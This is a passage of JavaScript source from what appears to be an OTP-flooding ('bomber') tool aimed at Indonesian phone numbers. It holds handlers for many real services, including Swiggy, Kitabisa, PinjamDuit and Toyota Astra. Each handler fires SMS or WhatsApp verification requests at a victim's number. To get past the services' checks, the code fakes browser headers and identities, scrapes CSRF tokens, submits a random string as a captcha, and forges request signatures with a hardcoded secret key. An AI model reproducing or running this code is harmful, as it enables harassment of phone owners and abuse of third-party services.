                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://mithaq.life',
                            'referer': 'https://mithaq.life/mithaq-register/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            action: 'woa_send_otp',
                            nonce: nonce,
                            phone: raw,
                            channel: 'whatsapp',
                            context: 'register'
                        }).toString()
                    });
                }, (data) => data?.success === true)
            },

            // WASL
            {
                name: 'WASL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '+' + raw;
                    else if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else raw = '+62' + raw;

                    const randomName = Array.from({length: 8}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://wasl.link/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfToken = null;
                    const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (metaMatch) csrfToken = metaMatch[1];
                    if (!csrfToken) {
                        const inputMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                        if (inputMatch) csrfToken = inputMatch[1];
                    }

                    const headers = {
                        'accept': 'application/json',
                        'accept-language': getRandomAcceptLanguage(),
                        'content-type': 'application/json',
                        'origin': 'https://wasl.link',
                        'referer': 'https://wasl.link/',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-origin',
                        'user-agent': profile.userAgent,
                        'cookie': cookieJar
                    };
                    if (csrfToken) headers['x-csrf-token'] = csrfToken;

                    return fetchApi('https://wasl.link/send-code', {
                        method: 'POST',
                        headers,
                        body: JSON.stringify({
                            phone: raw,
                            name: randomName
                        })
                    });
                }, (data, response) => data?.success === true || response?.status === 200)
            },

            // VDCLOUD
            {
                name: 'VDCLOUD',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = '+62' + raw;
                    else raw = '+62' + raw;

                    const email = `${Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('')}@gmail.com`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://vdcloud.slbus.in/web/signup', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://vdcloud.slbus.in/vd-cloud/api/v1/authenticate/mobile/request-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://vdcloud.slbus.in',
                            'referer': 'https://vdcloud.slbus.in/web/signup',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            mobile: raw,
                            login: email,
                            whatsapp: true,
                            message: false
                        })
                    });
                }, (data) => data?.result?.success === true)
            },

            // TFLOW
            {
                name: 'TFLOW',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = '+62' + raw;
                    else raw = '+62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const homeResp = await fetchApi('https://tflow.ly/create-app', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(homeResp);

                    const csrfResp = await fetchApi('https://tflow.ly/api/csrf-token', {
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://tflow.ly/create-app',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        }
                    });
                    updateCookies(csrfResp);

                    if (csrfResp.status !== 200) return csrfResp;
                    const csrfData = await csrfResp.json();
                    const csrfToken = csrfData.csrfToken;
                    if (!csrfToken) return csrfResp;

                    return fetchApi('https://tflow.ly/api/send-whatsapp-code', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://tflow.ly',
                            'referer': 'https://tflow.ly/create-app',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfToken,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            phoneNumber: raw,
                            _csrf: csrfToken
                        })
                    });
                }, (data) => data?.success === true)
            },

            // EZDEHAR
            {
                name: 'EZDEHAR',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = '+62' + raw;
                    else raw = '+62' + raw;

                    const randomEmail = `${Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('')}@gmail.com`;
                    const captcha = Array.from({length: 500}, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_'[Math.floor(Math.random() * 64)]).join('');

                    return fetchApi('https://ezdehar.qcharity.org/_vti_bin/QC/service.svc/SubmitUserCode', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json; charset=UTF-8',
                            'origin': 'https://ezdehar.qcharity.org',
                            'referer': 'https://ezdehar.qcharity.org/ar/Pages/Volunteer-Details.aspx?ID=69',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest'
                        },
                        body: JSON.stringify({
                            Id: 0,
                            Title: randomEmail,
                            Mobile: raw,
                            Captcha: captcha
                        })
                    });
                }, (data, response) => {
                    if (response?.status === 200) {
                        const text = String(data).trim();
                        if (/^\d+$/.test(text) && parseInt(text) > 0) return true;
                        if (data?.success === true || data?.d === true) return true;
                    }
                    return false;
                })
            },

            // SMARTWHATS
            {
                name: 'SMARTWHATS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw;
                    else raw = '62' + raw;

                    return fetchApi('https://wa.smart-whats.com/auth/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://wa.smart-whats.com',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            phone: raw
                        })
                    });
                }, (data) => data?.success === true)
            },

            // YOURMEDPASS
            {
                name: 'YOURMEDPASS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://yourmedpass.com/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    const csrfToken = csrfMatch ? csrfMatch[1] : '';
                    if (!csrfToken) return getResp;

                    return fetchApi('https://yourmedpass.com/register/send-code', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://yourmedpass.com',
                            'referer': 'https://yourmedpass.com/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfToken,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            phone_number: raw,
                            country_code: '62',
                            governorate: '',
                            country: 'ID'
                        })
                    });
                }, (data) => data?.success === true)
            },

            // AISAMARTH
            {
                name: 'AISAMARTH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw;
                    else raw = '62' + raw;

                    const phone = '%2B' + raw;

                    return fetchApi(`https://aisamarth-sso.workers.centa.org/send-otp?phone=${phone}`, {
                        method: 'GET',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'origin': 'https://aisamarth.centa.org',
                            'referer': 'https://aisamarth.centa.org/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent
                        }
                    });
                }, (data) => data?.success === true)
            },

            // PLASTIC4TRADE
            {
                name: 'PLASTIC4TRADE',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://plastic4trade.com/polymer-price-today-update-list-graph', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    const csrfToken = csrfMatch ? csrfMatch[1] : '';
                    if (!csrfToken) return getResp;

                    return fetchApi('https://plastic4trade.com/register/step1', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://plastic4trade.com',
                            'referer': 'https://plastic4trade.com/polymer-price-today-update-list-graph',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: csrfToken,
                            phoneno: raw,
                            countryCode: '+62'
                        }).toString()
                    });
                }, (data) => data?.status === true)
            },

            // SUBZERO
            {
                name: 'SUBZERO',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const resp = await fetchApi(`https://pair.subzero.gleeze.com/code?number=${raw}`, {
                        method: 'GET',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://pair.subzero.gleeze.com/pair',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent
                        }
                    });

                    return resp;
                }, (data) => data?.code !== undefined && data?.code !== null)
            },

            // PRESTIGE
            {
                name: 'PRESTIGE',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('+62')) raw = raw.substring(3);

                    const randomStr = Array.from({length: 13}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = `user${randomStr}${Date.now()}@gmail.com`;

                    return fetchApi('https://www.prestigeconstructions.com/api/apicall', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.prestigeconstructions.com',
                            'referer': 'https://www.prestigeconstructions.com/upcoming-projects',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest'
                        },
                        body: new URLSearchParams({
                            dynamicurl: 'employee/v2/customersendotp',
                            Mobile_No: raw,
                            Mobile_CountryCode: '+62',
                            Email: randomEmail,
                            whatsapp_nri: '1'
                        }).toString()
                    });
                }, (data, response) => {
                    if (response?.status === 200) {
                        if (data?.status === 'success' || data?.success === true) return true;
                        if (data?.message && data.message.includes('OTP')) return true;
                        return true;
                    }
                    return false;
                })
            },

            // TOYOTA ASTRA
            {
                name: 'TOYOTA ASTRA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomStr = Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = `user${randomStr}@gmail.com`;

                    const tokenizeResp = await fetchApi('https://data-web.tam-icm.com/api/public/vendors/tokenize', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://www.toyota.astra.co.id',
                            'referer': 'https://www.toyota.astra.co.id/'
                        },
                        body: JSON.stringify({
                            data: [raw, 'Yanto', randomEmail]
                        })
                    });

                    const tokenizeData = await tokenizeResp.json();
                    let phoneToken = null;
                    if (Array.isArray(tokenizeData)) {
                        for (const item of tokenizeData) {
                            if (item.token && item.status === 'Succeed') {
                                phoneToken = item.token;
                                break;
                            }
                        }
                    }
                    if (!phoneToken) return tokenizeResp;

                    return fetchApi('https://data-web.tam-icm.com/api/public/vendors/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://www.toyota.astra.co.id',
                            'referer': 'https://www.toyota.astra.co.id/'
                        },
                        body: JSON.stringify({
                            phoneNumber: phoneToken
                        })
                    });
                }, (data, response) => {
                    if (response?.status === 200) {
                        if (data?.statusCode === 'GNR-158-00000') return true;
                        if (data?.message === 'success') return true;
                        if (data?.status === 'success') return true;
                        return true;
                    }
                    return false;
                })
            },

            // BLUEORIGIN
            {
                name: 'BLUEORIGIN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw;
                    else if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else raw = '62' + raw;

                    return fetchApi('https://oscrmpub.blueorigin.co.id/membersrv/api/user/v1/send_verification_code', {
                        method: 'POST',
                        headers: {
                            'Host': 'oscrmpub.blueorigin.co.id',
                            'accept-language': 'id',
                            'Content-Type': 'application/json',
                            'Accept': 'application/json, text/plain, */*',
                            'x-locale': 'ID',
                            'User-Agent': profile.userAgent,
                            'Origin': 'https://oscrmpub.blueorigin.co.id',
                            'Referer': 'https://oscrmpub.blueorigin.co.id/'
                        },
                        body: JSON.stringify({
                            mobile_country_code: '62',
                            mobile: raw,
                            email: '',
                            code_type: 'whatsapp',
                            no_verify_flag: true
                        })
                    });
                }, (data, response) => response?.status === 200)
            },

            // SWIGGY
            {
                name: 'SWIGGY',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);

                    const deviceId = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const regPageResp = await fetchApi('https://www.swiggy.com/auth/register', {
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'platform': 'mweb',
                            'referer': 'https://www.swiggy.com/',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(regPageResp);

                    let csrfToken = '';
                    const cookieMatch = cookieJar.match(/(?:csrf_token|_csrf)=([^;]+)/);
                    if (cookieMatch) csrfToken = cookieMatch[1];

                    if (!csrfToken) {
                        const html = await regPageResp.text();
                        const metaMatch = html.match(/name="csrf-token"\s+content="([^"]+)"/);
                        const inputMatch = html.match(/name="_csrf"\s+value="([^"]+)"/);
                        const jsMatch = html.match(/csrf_token\s*=\s*"([^"]+)"/);
                        csrfToken = metaMatch?.[1] || inputMatch?.[1] || jsMatch?.[1] || 'jd1Q0w6HKoKoPV-8WWTNk6m_BrTsaLReJRlJN6HSGE';
                    }

                    return fetchApi('https://www.swiggy.com/mapi/auth/signup', {
                        method: 'POST',
                        headers: {
                            '__fetch_req__': 'true',
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://www.swiggy.com',
                            'platform': 'mweb',
                            'referer': 'https://www.swiggy.com/auth/register',
                            'user-agent': profile.userAgent,
                            'user-id': '0',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            name: 'haha',
                            email: '',
                            password: '',
                            referral_code: '',
                            mobile: raw,
                            countryCode: '62',
                            countryKey: 'ID',
                            _csrf: csrfToken
                        })
                    });
                }, (data) => data?.statusCode === 0)
            },

            // PINJAMDUIT
            {
                name: 'PINJAMDUIT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const deviceUuid = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    const ts = String(Date.now());

                    const baseHeaders = {
                        'Accept': '*/*',
                        'Accept-Language': getRandomAcceptLanguage(),
                        'Connection': 'keep-alive',
                        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                        'Origin': 'https://api.pinjamduit.co.id',
                        'Referer': 'https://api.pinjamduit.co.id/h5/download_selfmedia.html',
                        'Sec-Fetch-Dest': 'empty',
                        'Sec-Fetch-Mode': 'cors',
                        'Sec-Fetch-Site': 'same-origin',
                        'User-Agent': profile.userAgent,
                        'X-Requested-With': 'XMLHttpRequest',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform
                    };

                    const checkResp = await fetchApi('https://api.pinjamduit.co.id/gw/loan/credit-user/checkPhoneWeb', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: new URLSearchParams({
                            phone: raw,
                            mobilePhone: raw,
                            uuid: deviceUuid,
                            deviceId: 'wh',
                            appMarket: 'web',
                            appVersion: '99.99.99',
                            clientType: 'w',
                            ts: ts
                        }).toString()
                    });

                    const checkData = await checkResp.json();
                    const wybs = checkData?.data?.wybs || '';
                    if (!wybs) return checkResp;

                    return fetchApi('https://api.pinjamduit.co.id/gw/loan/credit-user/checkPhoneNext', {
                        method: 'POST',
                        headers: {
                            ...baseHeaders,
                            'ss': wybs
                        },
                        body: new URLSearchParams({
                            phone: raw,
                            mobilePhone: raw,
                            sms_service: '2',
                            sms_useage: '0',
                            deviceId: 'wh',
                            appMarket: 'web',
                            appVersion: '99.99.99',
                            clientType: 'w',
                            ts: String(Date.now())
                        }).toString()
                    });
                }, (data) => data?.code === '0')
            },

            // KITABISA
            {
                name: 'KITABISA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw;
                    else if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else raw = '62' + raw;

                    const SECRET_KEY = 'dacddb6b7538328bb2a83366444e427680bb8d9d1dec78167d12877037686e23';
                    const clientName = 'kanvas';
                    const timestamp = Math.floor(Date.now() / 1000);
                    const stringToSign = `${clientName}${timestamp}`;
                    const signature = require('crypto').createHmac('sha256', SECRET_KEY).update(stringToSign).digest('hex');

                    const requestId = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    return fetchApi('https://gate.kitabisa.com/wong/register/draft', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'content-type': 'application/json',
                            'origin': 'https://accounts.kitabisa.com',
                            'referer': 'https://accounts.kitabisa.com/',
                            'x-ktbs-api-version': '1.0.0',
                            'x-ktbs-client-name': clientName,
                            'x-ktbs-client-version': '1.0.0',
                            'x-ktbs-platform-name': 'kanvas',
                            'x-ktbs-request-id': requestId,
                            'x-ktbs-signature': signature,
                            'x-ktbs-time': String(timestamp),
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            full_name: 'hahahag',
                            username: raw,
                            otp_type: 'whatsapp'
                        })
                    });
                }, (data, response) => {
                    if (data?.response_code === '000000') return true;
                    if (data?.data && data.data.length > 0 && data.data[0]?.status === 'otp_form') return true;
                    if (data?.response_desc?.id === 'Success') return true;
                    if (data?.message && data.message.toLowerCase().includes('success')) return true;
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // VYAPAR
            {
                name: 'VYAPAR',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    return fetchApi(`https://vyaparapp.in/resend/otp?email=${raw}&country_code=62`, {
                        method: 'GET',
                        headers: {
                            'accept': '*/*',
                            'x-requested-with': 'XMLHttpRequest',
                            'User-Agent': profile.userAgent
                        }
                    }, 915000);
                }, (data) => data?.status === 'success')
            },

            // SAMPINGAN
            {
                name: 'SAMPINGAN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const email = `user${Date.now()}@gmail.com`;
                    const uaList = [
                        'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.6045.163 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 12; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.5993.111 Mobile Safari/537.36'
                    ];
                    const randomUa = uaList[Math.floor(Math.random() * uaList.length)];

                    let contextId = '';

                    try {
                        const regResp = await fetchApi('https://account.sampingan.co/v1/register', {
                            method: 'POST',
                            headers: {
                                'Content-Type': 'application/json',
                                'Accept': 'application/json',
                                'User-Agent': randomUa
                            },
                            body: JSON.stringify({
                                agent: {
                                    name: 'uanto',
                                    gender: 'MALE',
                                    dob: '2000-02-02T00:00:00Z',
                                    email: email,
                                    province_id: '7',
                                    city_id: '656',
                                    phone_number: raw,
                                    city_name: 'Kab. Kaur',
                                    country_code: '+62',
                                    privacy_policy_version: '1',
                                    tos_version: '1'
                                }
                            })
                        }, 930000);

                        const regText = await regResp.text();
                        try {
                            const regData = JSON.parse(regText);
                            contextId = regData?.context_id || '';
                        } catch (e) {
                            const match = regText.match(/"context_id":"([^"]+)"/);
                            if (match) contextId = match[1];
                        }
                    } catch (e) {
                    }

                    await new Promise(r => setTimeout(r, 500));

                    try {
                        await fetchApi('https://auth.sampingan.co/v1/otp', {
                            method: 'POST',
                            headers: {
                                'Content-Type': 'application/json',
                                'Accept': 'application/json',
                                'User-Agent': randomUa
                            },
                            body: JSON.stringify({
                                country_code: '+62',
                                phone_number: raw,
                                context_id: contextId
                            })
                        }, 930000);
                    } catch (e) {
                    }

                    return new Response(JSON.stringify({ success: true }), { status: 200 });
                }, () => true)
            },

            // BONUSBELANJA
            {
                name: 'BONUSBELANJA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const randomNum = Math.floor(Math.random() * 5000) + 1;
                    const randomName = `User${randomNum}`;
